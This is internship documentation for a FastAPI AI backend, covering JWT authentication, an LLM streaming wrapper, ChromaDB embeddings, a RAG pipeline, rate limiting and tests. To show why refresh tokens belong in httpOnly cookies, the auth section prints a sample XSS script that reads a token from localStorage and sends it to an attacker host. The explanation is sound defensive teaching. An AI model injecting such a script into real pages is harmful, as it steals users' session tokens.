# TechEnd AI Backend — Complete Project Documentation
### Weeks 1–4 | Om's Internship Roadmap

---

## Table of Contents

1. [Project Overview](#1-project-overview)
2. [Development Environment](#2-development-environment)
3. [Project Architecture](#3-project-architecture)
4. [Week 1 — Secure Auth API (Asset #1)](#4-week-1--secure-auth-api-asset-1)
5. [Week 2 — LLM Service Wrapper (Asset #2)](#5-week-2--llm-service-wrapper-asset-2)
6. [Week 3 — Embeddings and Vector Store](#6-week-3--embeddings-and-vector-store)
7. [Week 4 — RAG Pipeline (Asset #3)](#7-week-4--rag-pipeline-asset-3)
8. [Production Hardening](#8-production-hardening)
9. [Testing](#9-testing)
10. [Git Workflow](#10-git-workflow)
11. [Key Concepts Reference](#11-key-concepts-reference)
12. [File Structure Reference](#12-file-structure-reference)

---

## 1. Project Overview

**Project Name:** TechEnd AI Backend
**Track:** AI Backend Engineer + Agent Systems Developer
**Duration:** 8 Weeks (Weeks 1–4 documented here)
**Stack:** Python, FastAPI, SQLAlchemy, LangChain, ChromaDB, Groq/Llama, Docker

### What This Project Is

A production-grade AI backend that TechEnd deploys for clients. It is one integrated FastAPI application with multiple AI capabilities:

```
/auth/*        → User authentication and token management
/generate      → LLM text generation with streaming
/documents/*   → Document ingestion, semantic search, RAG Q&A
/agent/*       → AI agents (Week 5)
/report/*      → Multi-agent pipelines (Week 6)
```

### Why One Project — Not Six

Real production AI backends are not separate projects per feature. They are one deployable unit with multiple capabilities. Every asset is a router inside the same FastAPI application, sharing auth, database, and config infrastructure.

---

## 2. Development Environment

### Stack

```
Windows
└── WSL2 (Ubuntu)          — Linux development environment
    └── Docker Desktop      — Container runtime
        └── Project Container
            ├── FastAPI application
            ├── Python dependencies
            ├── SQLite database
            └── ChromaDB vector store
```

### Why This Setup

**WSL2** — Production servers run Linux. Developing on Linux means no surprises at deployment. Your code behaves identically in development and production.

**Docker** — Complete isolation. All dependencies, the database, everything lives inside the container. Delete the container — your PC has nothing left behind. Reproducible builds across any machine.

### Key Commands

```bash
docker compose up --build    # Build and start (after requirements change)
docker compose up            # Start (no changes to dependencies)
docker compose down          # Stop and remove containers
docker compose exec api bash # Open shell inside container
docker compose exec api pytest tests/ -v  # Run tests
docker compose logs api      # View logs
```

### VS Code Setup

Connect VS Code to WSL via Remote-WSL extension. All development happens inside WSL — not Windows. Extensions installed inside WSL:

- Python + Pylance — language support
- Docker — container management
- REST Client — API testing via .http files
- GitLens — git history visualization

---

## 3. Project Architecture

### Layered Architecture — Why It Exists

Every file has one job and one reason to change. This is called Separation of Concerns.

```
routers/     → HTTP only. Receive requests, return responses.
             → Does NOT know how JWT is created or how DB works.

services/    → Business logic. What happens when a user registers.
             → Does NOT know about HTTP. Does NOT know about hashing algorithms.

core/        → Pure utilities. JWT creation, password hashing, DB connection.
             → No business logic. Just tools.

schemas/     → Shape of data in and out of the API.
             → Input validation + output filtering.

models/      → Database table definitions.
             → Shape of data in storage.
```

### Why This Separation Matters

When something breaks — you know exactly which file to open.
When requirements change — changing one layer doesn't break others.
When you add a CLI tool later — business logic in services is reusable without HTTP.

### Request Flow

```
HTTP Request arrives
    ↓
Router — validates shape via Pydantic schema
    ↓
Dependency — checks auth, provides DB session
    ↓
Service — executes business logic
    ↓
Core utilities — hashing, JWT, DB queries
    ↓
Response — filtered through response schema
    ↓
HTTP Response sent
```

---

## 4. Week 1 — Secure Auth API (Asset #1)

### The Problem Being Solved

The web is stateless. Servers forget you after every request. Authentication answers one question on every single request: "Who is this person and are they allowed to do this?"

### Why JWT — Not Sessions

**Old approach (Sessions):**
Server stores your session in memory/database. Every request requires a database lookup. At scale — millions of users — this is expensive. Multiple servers must share session storage.

**Modern approach (JWT):**
You carry proof of who you are. Server gives you a cryptographically signed token at login. Every request sends the token. Server verifies it without touching the database.

The shift: from server remembering you → to you proving yourself on every request.

### What a JWT Is

A JWT is a string with three parts separated by dots:

```
HEADER.PAYLOAD.SIGNATURE
```

**Header** — algorithm used to sign (HS256)
**Payload** — your data: user ID, email, expiry time, token type
**Signature** — cryptographic proof only your server could create

The payload is Base64 encoded — NOT encrypted. Anyone can decode and read it. Security comes from the signature, not from hiding the data.

**Never put passwords or sensitive data in JWT payload.**

### Why Two Tokens

One long-lived token creates one problem: if stolen, the attacker has access until it expires. You cannot revoke it — the server has no memory of sessions.

**Solution — two tokens with different purposes:**

```
Access Token
  → Lives 15 minutes
  → Sent in every API request header
  → If stolen: attacker has 15 minutes maximum
  → Stored in JavaScript memory

Refresh Token  
  → Lives 7 days
  → Only used to get a new access token
  → Never touches regular API routes
  → Stored in httpOnly cookie (JavaScript cannot read it)
```

### Why httpOnly Cookie for Refresh Token

**XSS Attack (Cross-Site Scripting):**
Malicious JavaScript injected into your frontend tries to steal tokens:

```javascript
// Attacker's injected script
const token = localStorage.getItem('refresh_token');
fetch('https://attacker.com/steal?token=' + token);
```

If the refresh token is in localStorage — stolen. If it's in an httpOnly cookie — JavaScript cannot read it. The attack finds nothing.

**Three cookie flags for complete protection:**
```
HttpOnly   → JavaScript cannot read it → blocks XSS
Secure     → HTTPS only → blocks network interception
SameSite   → same origin only → blocks CSRF
```

### How the Signature Works

```
SIGNATURE = HMAC-SHA256(header + "." + payload, SECRET_KEY)
```

The SECRET_KEY never leaves the server. When you send a token back, the server recomputes the signature. If it matches — genuine. If not — forged or tampered.

### Password Storage — bcrypt

**Never store plain passwords. Ever.**

bcrypt adds a random salt before hashing:
```
hash("hello123")           → always same result → vulnerable to rainbow tables
hash("hello123" + random)  → different every time → rainbow tables useless
```

bcrypt is deliberately slow (cost factor 12). Slow for attackers attempting brute force. Negligible for a single legitimate login.

### Files Built

**`app/config.py`** — Loads all settings from `.env` using Pydantic BaseSettings. Fails fast at startup if required variables are missing. `lru_cache` ensures `.env` is read once only.

**`app/core/database.py`** — Async SQLAlchemy engine, session factory, Base class for models, `get_db` dependency with automatic commit/rollback.

**`app/core/security.py`** — `hash_password()`, `verify_password()`, `create_access_token()`, `create_refresh_token()`, `verify_token()`. JWT tokens include a `type` field (`"access"` or `"refresh"`) so refresh tokens cannot be used as access tokens.

**`app/models/user.py`** — User database table. Indexed columns for fast lookups. `unique=True` enforced at database level. `hashed_password` — never the plain password.

**`app/schemas/auth.py`** — `UserRegister` with validators (min 3 chars username, min 8 chars password, uppercase required, number required). `UserResponse` never includes `hashed_password`. `model_config = {"from_attributes": True}` allows reading from SQLAlchemy objects.

**`app/services/auth.py`** — `register_user()`, `login_user()`, `get_current_user()`. Login returns same error for wrong email AND wrong password — prevents user enumeration.

**`app/routers/auth.py`** — Five endpoints. `secure=True` on cookie only in production environment. Development uses `secure=False` so cookies work on HTTP localhost.

**`app/core/dependencies.py`** — `get_current_user` as a reusable FastAPI dependency. Any route that needs auth just declares `current_user: User = Depends(get_current_user)`. Defined once, used everywhere.

### Endpoints

```
POST /auth/register  → 201 Created, returns UserResponse
POST /auth/login     → 200 OK, returns access_token, sets refresh cookie
POST /auth/refresh   → 200 OK, returns new access_token (reads cookie)
POST /auth/logout    → 200 OK, deletes refresh cookie
GET  /auth/me        → 200 OK, returns current user (protected)
```

---

## 5. Week 2 — LLM Service Wrapper (Asset #2)

### What LangChain Is — And Why

LangChain is a framework providing standard building blocks for LLM applications. Think of it like SQLAlchemy — a unified interface to any database. LangChain is a unified interface to any LLM provider.

Without LangChain — switching from Groq to OpenAI requires rewriting integration code.
With LangChain — one import line changes.

### Why Groq

- Free tier, no payment required
- Extremely fast inference (custom LPU hardware)
- Runs Llama 3 — open source, well documented
- Clean API, no SDK migration issues

### Streaming — Why It Matters

Without streaming: user waits 15 seconds seeing nothing, then gets a wall of text.
With streaming: tokens appear word by word as they're generated. Like ChatGPT's typing effect.

**Why async is critical for streaming:**
FastAPI runs on a single event loop. Without async, generating for one user freezes the entire server for 15-30 seconds. With async and `await`, while waiting for the next token, the server handles other users.

### SSE Format

Server-Sent Events — the standard for server-to-client streaming:

```
data: FastAPI

data:  is

data:  a

data:  modern

data: [DONE]
```

Each event starts with `data: ` and ends with two newlines. `[DONE]` signals stream completion.

### Temperature

```
0.0  → deterministic, always picks most likely token
       use for: code, factual Q&A, structured output

0.7  → balanced creativity and coherence  
       use for: general conversation

1.0+ → highly random, creative
       use for: creative writing, brainstorming
```

### Files Built

**`app/core/llm_client.py`** — `get_llm()` factory function. Returns configured `ChatGroq` instance. Accepts temperature, streaming, model parameters. `model or settings.LLM_MODEL` — request can override default model.

**`app/schemas/llm.py`** — `GenerateRequest` with validators for temperature (0.0-2.0), max_tokens (1-4000), non-empty user_message. `GenerateResponse` includes token counts for cost tracking.

**`app/services/llm.py`** — `generate_text()` for complete responses, `generate_text_stream()` for SSE streaming. Both use `ainvoke` / `astream` — async versions. Never use `invoke` in FastAPI routes.

**`app/routers/llm.py`** — `POST /generate`. If `stream: true` returns `StreamingResponse`. If `stream: false` returns complete `GenerateResponse`. Same endpoint, two behaviors.

### Endpoints

```
POST /generate
  Body: { system_prompt, user_message, temperature, max_tokens, stream, model }
  stream: false → complete JSON with content + token counts
  stream: true  → SSE stream of tokens ending with [DONE]
```

---

## 6. Week 3 — Embeddings and Vector Store

### The Problem — Why Keyword Search Fails

```
Document says: "Late payments incur a 2% monthly fee"
User asks:     "What happens if I don't pay on time?"
```

Keyword search finds no match — zero shared words. But the meaning is identical.

Keyword search is syntactic — matches symbols.
We need semantic search — matches meaning.

### What Embeddings Are

An embedding is a list of numbers (a vector) that represents meaning:

```
"payment terms"  → [0.2, 0.8, 0.1, 0.9, ...]  (384 numbers)
"invoice dates"  → [0.2, 0.7, 0.1, 0.8, ...]  (similar pattern)
"weather today"  → [0.9, 0.1, 0.7, 0.2, ...]  (different pattern)
```

Sentences with similar meanings produce vectors that are mathematically close. Dissimilar sentences produce vectors that are far apart.

**How the model learned this:** Trained on billions of sentences. Words appearing in similar contexts get similar vectors. "Payment" and "invoice" appear near "due", "settled", "amount" — their vectors move close together.

### Cosine Similarity — Measuring Closeness

Measures the angle between two vectors. Range: -1 to 1.

```
1.0  → identical meaning
0.5+ → similar meaning
0.0  → unrelated
-1.0 → opposite meaning
```

Proven results from our implementation:
```
Payment vs Invoice:  0.5156  ← correctly identified as similar
Payment vs Weather:  0.0332  ← correctly identified as unrelated
Invoice vs Weather: -0.0580  ← correctly identified as opposite domains
```

### Why Chunks — Not Whole Documents

**Vector dilution:** A 50-page contract embedded as one vector becomes an average of all its topics. The vector is specific to nothing. A payment clause chunk produces a sharp, focused vector.

**Token limits:** Embedding models have maximum input sizes (usually 512-8192 tokens). Large documents cannot be embedded as one unit.

**Retrieval precision:** You want to retrieve the payment paragraph, not the entire contract. Smaller chunks = more precise retrieval = LLM reads only relevant content = better answers.

**Overlap:** 50 token overlap between chunks ensures no context is lost at chunk boundaries. Last 50 tokens of chunk N become first 50 tokens of chunk N+1.

### Embedding Model — all-MiniLM-L6-v2

Runs locally inside the container. No API calls. No rate limits. Free forever.

**Why local over API-based:**
- Privacy — client documents never leave your infrastructure
- Cost — free at any volume
- Speed — no network round trip
- Offline — works without internet

Trade-off: 90MB larger Docker image, slightly slower first startup.

### ChromaDB

A vector database. Stores vectors and searches by similarity — not exact match.

```
Regular DB:  SELECT * FROM docs WHERE text LIKE '%payment%'
ChromaDB:    find 5 vectors closest to [0.2, 0.8, 0.1, ...]
```

Uses `PersistentClient` — data survives container restarts via Docker named volume.

### Files Built

**`app/core/embeddings.py`** — `get_embedding_model()` with `lru_cache`. Loads `all-MiniLM-L6-v2` once, reuses forever. `normalize_embeddings=True` for accurate cosine similarity.

**`app/core/vectorstore.py`** — `get_vectorstore()` with `lru_cache`. ChromaDB persistent client. Collection named "documents". Embedding function wired — ChromaDB auto-embeds on add and search.

---

## 7. Week 4 — RAG Pipeline (Asset #3)

### What RAG Is

Retrieval Augmented Generation. The LLM doesn't answer from training memory. It reads retrieved document chunks and reasons over them.

```
User question
    ↓
Convert to vector
    ↓
ChromaDB finds closest chunks
    ↓
Retrieved chunks sent to LLM as context
    ↓
LLM reads chunks and generates precise answer
    ↓
Answer + source citations returned
```

### Why RAG Beats Fine-tuning For This Use Case

Fine-tuning bakes knowledge into model weights permanently. When data changes — retrain. Expensive, slow.

RAG keeps the model unchanged. New document? Add it to ChromaDB. Immediately available. Zero retraining.

### The RAG Prompt Structure

```
SYSTEM: "You are a document assistant. Answer only from the provided context.
         If the answer is not in the context, say you don't know."

USER: "Context:
       [Source 1 - contract.pdf]
       Payment terms are due within 30 days...

       [Source 2 - contract.pdf]  
       Late payments incur a 2% monthly fee...

       Question: What are the payment terms?"
```

**Why `temperature=0.1` for RAG:**
Factual document Q&A needs precision, not creativity. Low temperature keeps the LLM close to what the context actually says.

**Why "say you don't know":**
Without this instruction the LLM fills gaps with confident-sounding invented information. This single rule is what separates reliable RAG from hallucinating RAG.

### Source Citations

Every answer includes which document and chunk it came from. Users can verify answers against original sources. Auditability — any claim can be traced back to a specific document.

### Chunking Strategy

`RecursiveCharacterTextSplitter` — tries boundaries in order:
1. `\n\n` — paragraph breaks (most meaningful)
2. `\n` — line breaks
3. `. ` — sentence endings
4. ` ` — word boundaries
5. Individual characters (last resort)

Always tries the most meaningful boundary first.

### Files Built

**`app/services/document.py`** — `ingest_document()`, `query_documents()`, `answer_question()`, `answer_question_stream()`, `list_documents()`, `delete_document()`. Temporary files cleaned up in `finally` blocks.

**`app/schemas/document.py`** — `DocumentResponse`, `QueryRequest` (with `stream` field), `QueryResult`, `RAGResponse`, `SourceReference`.

**`app/routers/document.py`** — Five endpoints. Upload validates file type and size (10MB max). `/ask` supports both streaming and non-streaming based on `stream` flag.

### Endpoints

```
POST /documents/upload       → ingest PDF, DOCX, TXT into ChromaDB
POST /documents/query        → semantic search, return chunks + scores
POST /documents/ask          → full RAG: retrieve → generate → cite
  stream: false → complete JSON: answer + sources + token count
  stream: true  → SSE tokens, then [SOURCES] event, then [DONE]
GET  /documents/             → list all ingested documents
DELETE /documents/{doc_id}   → remove document and its vectors
```

---

## 8. Production Hardening

### Rate Limiting

**Why:** Brute force protection. Without rate limiting, an attacker can try thousands of password combinations. With rate limiting, they get 5 attempts per minute.

**What:** `slowapi` library. Rate limit per IP address.

```
POST /auth/login     → 5 requests per minute
POST /auth/register  → 3 requests per minute
```

**Response on limit exceeded:**
```json
{
  "error": true,
  "code": "RATE_LIMIT_EXCEEDED",
  "message": "Too many requests. Please slow down.",
  "details": {"limit": "5 per 1 minute"}
}
```

HTTP 429 with `Retry-After` header.

**In tests:** Rate limiting bypassed using a module-level `TESTING` flag. Each test request gets a unique UUID as its rate limit key — limits never accumulate.

### Request Logging Middleware

Every request logged with: method, path, status code, duration in ms, client IP.
`X-Process-Time` header added to every response.

Monitoring tools use this to detect performance regressions and alert on errors.

### Standardised Error Responses

Every error — validation, auth, rate limit, not found — returns the same shape:

```json
{
  "error": true,
  "code": "UNAUTHORIZED",
  "message": "Invalid email or password",
  "details": null
}
```

Consistent shape means frontend can handle all errors with one code path.

### 30 Second Timeout

LLM calls have `request_timeout=30`. If Groq doesn't respond in 30 seconds — request fails with 504 Gateway Timeout. Prevents requests hanging indefinitely.

### Environment-Aware Configuration

```
ENVIRONMENT=development → secure=False cookie, samesite=lax
ENVIRONMENT=production  → secure=True cookie, samesite=strict
ENVIRONMENT=testing     → rate limiting bypassed
```

One codebase. Different behavior per environment. Controlled entirely by environment variables.

---

## 9. Testing

### Philosophy

We test our business logic — not library behavior.

What we test:
- Can a user register with valid data?
- Does registration reject duplicate emails?
- Does login return correct tokens?
- Does a wrong password get rejected?
- Does a protected route reject invalid tokens?
- Does the response hide sensitive data?

What we don't test:
- Whether FastAPI works
- Whether SQLAlchemy works
- Whether JWT libraries work

### Test Infrastructure

**In-memory database:** Tests use `sqlite+aiosqlite:///:memory:` — exists only during the test, deleted after. Real database never touched.

**Dependency override:** `app.dependency_overrides[get_db] = override_get_db` — replaces real database with test database for the duration of each test. Zero changes to actual route code.

**Fresh database per test:** `setup_database` fixture creates all tables before each test, drops them after. Tests cannot affect each other.

**Fixtures:** `registered_user` and `auth_token` — reusable setup that any test can declare as a parameter.

### Test Results

```
14 tests — 14 passing

TestRegister:
  ✓ test_register_success
  ✓ test_register_duplicate_email
  ✓ test_register_invalid_email
  ✓ test_register_weak_password
  ✓ test_register_hides_password

TestLogin:
  ✓ test_login_success
  ✓ test_login_sets_cookie
  ✓ test_login_wrong_password
  ✓ test_login_wrong_email
  ✓ test_login_same_error_for_wrong_email_and_password

TestProtectedRoutes:
  ✓ test_me_with_valid_token
  ✓ test_me_without_token
  ✓ test_me_with_fake_token
  ✓ test_me_hides_sensitive_data
```

### Running Tests

```bash
docker compose exec api pytest tests/ -v
```

---

## 10. Git Workflow

### Branch Strategy

```
main                    → always stable, always deployable
feature/xyz             → short-lived, one feature, merged and deleted
```

Never commit directly to main. Every feature gets its own branch.

### Commit Convention

```
feat(scope):     new feature
fix(scope):      bug fix
test(scope):     adding tests
refactor(scope): restructuring without behavior change
docs(scope):     documentation
chore(scope):    maintenance
```

Example:
```
feat(auth): add rate limiting 5/min login, 3/min register

Brute force protection using slowapi per IP address.
Returns 429 with Retry-After header on limit exceeded.
```

### Feature Lifecycle

```bash
git checkout main
git checkout -b feature/what-im-building
# ... work, commit atomically ...
git checkout main
git merge feature/what-im-building --no-ff
git branch -d feature/what-im-building
git push origin --delete feature/what-im-building
```

`--no-ff` creates a merge commit — your history shows features as grouped units.

### Tags — Milestone Markers

```bash
git tag -a v0.1-core-assets -m "description"
git push origin --tags
```

Tags are permanent. Branches are temporary. Use tags for milestones, releases, checkpoints.

### Project Tags

```
v0.1-core-assets         → Weeks 1-4 core functionality working
v0.2-production-hardened → Rate limiting, middleware, tests added
v0.3-assets-complete     → All Asset 1-3 spec requirements met
```

### Useful Commands

```bash
git log --oneline --graph --decorate --all  # visual history
git tag -a vX.X -m "message"               # create tag
git push origin --tags                      # push all tags
git branch -d feature/xyz                  # delete local branch
git push origin --delete feature/xyz       # delete remote branch
```

---

## 11. Key Concepts Reference

### Why Async Everywhere

FastAPI runs on a single event loop — like a chef who handles multiple orders simultaneously. Without async, the chef stares at boiling water doing nothing. With async, while waiting for the database or LLM, the server handles other requests.

Rules:
- All database calls use `await`
- LLM calls use `await llm.ainvoke()` or `async for chunk in llm.astream()`
- Never use `time.sleep()` — use `await asyncio.sleep()`
- Never use `invoke()` in FastAPI routes — always `ainvoke()`

### Dependency Injection

FastAPI's most powerful feature. Dependencies are functions that run before your route:

```python
# Define once
async def get_current_user(token: str = Depends(oauth2_scheme), db = Depends(get_db)):
    # verify token, return user

# Use anywhere
@router.get("/me")
async def get_me(current_user: User = Depends(get_current_user)):
    return current_user
```

Benefits: testable (override in tests), reusable (one definition, many routes), composable (dependencies can depend on dependencies).

### lru_cache Pattern

```python
@lru_cache()
def get_settings() -> Settings:
    return Settings()
```

Run once, cache forever. Used for settings, embedding model, vector store — anything expensive to initialize that doesn't change.

Important: changing `.env` requires container restart because settings are cached in memory at startup.

### Fail Fast

Required config with no default → app refuses to start with a clear error:
```
pydantic_core.ValidationError: SECRET_KEY field required
```

Better to crash at startup than to fail silently during user requests at 2am.

### Environment Variables — Never Hardcode Secrets

```
.env          → real secrets, never committed to git
.env.example  → placeholder values, committed to git
.gitignore    → .env listed here
```

---

## 12. File Structure Reference

```
techend-ai-backend/
├── app/
│   ├── __init__.py
│   ├── main.py              # FastAPI app, middleware, routers, lifespan
│   ├── config.py            # All settings from .env via Pydantic BaseSettings
│   │
│   ├── core/
│   │   ├── __init__.py
│   │   ├── database.py      # Async SQLAlchemy engine, session, Base
│   │   ├── dependencies.py  # get_current_user — reusable auth dependency
│   │   ├── embeddings.py    # HuggingFace embedding model (local)
│   │   ├── errors.py        # Standardised error response format
│   │   ├── llm_client.py    # get_llm() factory — ChatGroq configuration
│   │   ├── middleware.py    # Request logging, X-Process-Time header
│   │   ├── rate_limiter.py  # slowapi limiter, exceeded handler
│   │   ├── security.py      # hash_password, verify_password, JWT operations
│   │   └── vectorstore.py   # ChromaDB persistent client
│   │
│   ├── models/
│   │   ├── __init__.py
│   │   └── user.py          # User table definition
│   │
│   ├── routers/
│   │   ├── __init__.py
│   │   ├── auth.py          # /auth/* endpoints
│   │   ├── document.py      # /documents/* endpoints
│   │   └── llm.py           # /generate endpoint
│   │
│   ├── schemas/
│   │   ├── __init__.py
│   │   ├── auth.py          # UserRegister, UserLogin, TokenResponse, UserResponse
│   │   ├── document.py      # DocumentResponse, QueryRequest, RAGResponse
│   │   └── llm.py           # GenerateRequest, GenerateResponse
│   │
│   └── services/
│       ├── __init__.py
│       ├── auth.py          # register_user, login_user, get_current_user
│       ├── document.py      # ingest, query, answer, list, delete
│       └── llm.py           # generate_text, generate_text_stream
│
├── tests/
│   ├── __init__.py
│   ├── conftest.py          # Test DB, client fixture, auth fixtures
│   └── test_auth.py         # 14 tests for Asset #1
│
├── .env                     # Real secrets — never commit
├── .env.example             # Placeholder values — commit this
├── .gitignore               # .env, __pycache__, *.db, .pytest_cache
├── docker-compose.yml       # Service definition, volumes, ports
├── Dockerfile               # Container build instructions
├── pytest.ini               # asyncio_mode = auto
├── requests.http            # REST client test file
└── requirements.txt         # Pinned dependencies
```

---

## Environment Variables Reference

```env
# Auth
SECRET_KEY=minimum-32-character-secret-key
ALGORITHM=HS256
ACCESS_TOKEN_EXPIRE_MINUTES=15
REFRESH_TOKEN_EXPIRE_DAYS=7

# Database
DATABASE_URL=sqlite+aiosqlite:///./auth.db

# Environment
ENVIRONMENT=development  # development | production | testing

# LLM
LLM_MODEL=llama-3.1-8b-instant
LLM_MAX_TOKENS=1000
GROQ_API_KEY=your-groq-key

# RAG
CHUNK_SIZE=512
CHUNK_OVERLAP=50
RETRIEVAL_K=3
```

---

## Dependencies Reference

```
fastapi              → web framework
uvicorn              → ASGI server
python-jose          → JWT creation and verification
passlib[bcrypt]      → password hashing
bcrypt==3.2.2        → pinned for passlib compatibility
python-dotenv        → .env file loading
sqlalchemy           → async ORM
aiosqlite            → async SQLite driver
pydantic[email]      → data validation with email support
pydantic-settings    → settings from environment variables
httpx                → async HTTP client (used in tests)
pytest               → test framework
pytest-asyncio       → async test support
slowapi              → rate limiting
langchain            → LLM framework
langchain-groq       → Groq provider integration
chromadb             → vector database
langchain-chroma     → LangChain ChromaDB integration
langchain-huggingface → HuggingFace embeddings integration
sentence-transformers → local embedding model
tiktoken             → token counting
pypdf                → PDF text extraction
python-docx          → DOCX support
docx2txt             → DOCX text extraction for LangChain
python-multipart     → file upload support
```

---

*TechEnd Software — Om's Internship Documentation | Weeks 1–4*
*Next: Week 5 — AI Agents (ReAct pattern, AgentExecutor, tools)*